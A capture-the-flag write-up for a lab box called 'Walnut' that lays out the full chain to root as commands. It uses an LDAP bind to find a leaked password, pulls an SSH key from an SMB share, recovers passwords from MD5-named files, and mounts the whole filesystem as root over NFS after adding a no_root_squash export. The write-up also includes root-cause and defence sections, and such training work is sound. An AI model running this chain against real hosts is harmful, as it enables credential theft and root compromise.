# Walnut (Medium) - Linux

**HackSmarter lab:** https://www.hacksmarter.org/courses/966a53e1-2045-42c5-9724-0efbe438172e/take

> **Chain:** OpenLDAP bind (with the *POSIX* DN convention, not AD) -> password leaked in an LDAP `description` -> writable SMB share leaks an SSH key -> MD5-named password files -> a user who can write `/etc/exports` via a POSIX ACL and restart NFS -> `no_root_squash` root mount.
> Flags are per-deployment and read live - not published here.

## The "try harder" gate

Given `larryburns : <pass>`. The creds are **rejected on SSH** and only **Guest on SMB** - the brief teases that they aren't wrong, you're using them wrong. The host runs **OpenLDAP** (not AD), so the bind DN follows the POSIX convention `uid=<user>,ou=People,dc=walnut,dc=local`, not the AD `cn=` style testers reach for first:

```
$ ldapsearch -x -H ldap://$T -D 'uid=larryburns,ou=People,dc=walnut,dc=local' -w '<pass>' -b 'dc=walnut,dc=local'
...
uid: automation
description: old pw <REDACTED> please change pw on all servers
```

Admins leave passwords in `description`. That one is for the `automation` account.

## automation -> SSH key -> user flag

`automation`'s password works on **SMB** (not SSH), and its share is read/write and maps to its home:

```
$ nxc smb $T -u automation -p '<desc-pw>' --shares     # automation  READ,WRITE
$ smbclient //$T/automation -U automation%'<desc-pw>' -c 'get user.txt; cd .ssh; get id_rsa'
$ chmod 600 id_rsa && ssh -i id_rsa automation@$T       # foothold; user.txt is the user flag
```

## Local secrets: MD5-named password files

`automation`'s home has `scripts/runScript.sh` (runs `su - "$1" -c "$2" < .hidden/md5("$1")`) and `.hidden/` full of files **named by `md5(username)`**. Obfuscation-by-hashing is not a control - reverse it against `/etc/passwd`:

```
$ for u in $(cut -d: -f1 /etc/passwd); do
    h=$(printf %s "$u" | md5sum | cut -d' ' -f1)
    [ -f ~/.hidden/$h ] && echo "$u = $(cat ~/.hidden/$h)"
  done
localjob1 = ...   localjob2 = ...   localjob3 =    localjob4 = ...
```

`localjob3`'s file is empty - but there's a `.hidden/<hash>.bak` beside it with the real value. (Always check for a `.bak` next to an emptied secret.)

## root via NFS no_root_squash (the create-the-export variant)

`localjob3` is the useful one:

```
$ su - localjob3     # pw from the .bak
$ sudo -l
  (ALL) NOPASSWD: /usr/bin/systemctl restart nfs-kernel-server.service
$ ls -l /etc/exports   # -> trailing '+'  (a POSIX ACL hides a write grant)
$ getfacl /etc/exports
  user:localjob3:rw-
```

So localjob3 can **write the export table** (via the ACL) **and reload NFS**. `/etc/exports` has no live exports - I *create* one with root-squashing off, then mount it as root from the attacker box:

```
localjob3$ echo '/ *(rw,sync,no_root_squash,insecure,no_subtree_check)' >> /etc/exports
localjob3$ sudo /usr/bin/systemctl restart nfs-kernel-server.service
attacker$ sudo mount -t nfs -o vers=3 $T:/ /mnt/w
attacker$ cat /mnt/w/root/root.txt       # root flag (read as root over the mount)
```

## Why it works / root cause

- **OpenLDAP != AD:** the POSIX `uid=...,ou=People` bind DN is the whole foothold; muscle-memory AD binds fail and hide a valid credential.
- **Secrets in directory attributes and in share-exposed home dirs** (the `description` password, the `.ssh` key on a writable share).
- **A POSIX ACL grant is invisible in `ls -l`** except for the `+`; it gave localjob3 write to `/etc/exports` that the rwx triad denied.
- **`no_root_squash` + the ability to write/reload the export table = root.** The NOPASSWD NFS restart was harmless on its own; combined with the ACL write it is a full root path.

## Defence

- Don't store passwords in LDAP `description`/`info`; restrict read of credential-bearing attributes.
- Don't map a user's home to a writable SMB share that exposes `.ssh`.
- Audit POSIX ACLs (`getfacl`) on sensitive config files, not just the rwx bits; never grant a low-priv user write to `/etc/exports`.
- Never export filesystems with `no_root_squash`; scope exports to specific hosts/paths; a NOPASSWD service-restart of a config whose file the user can edit is itself a privesc.
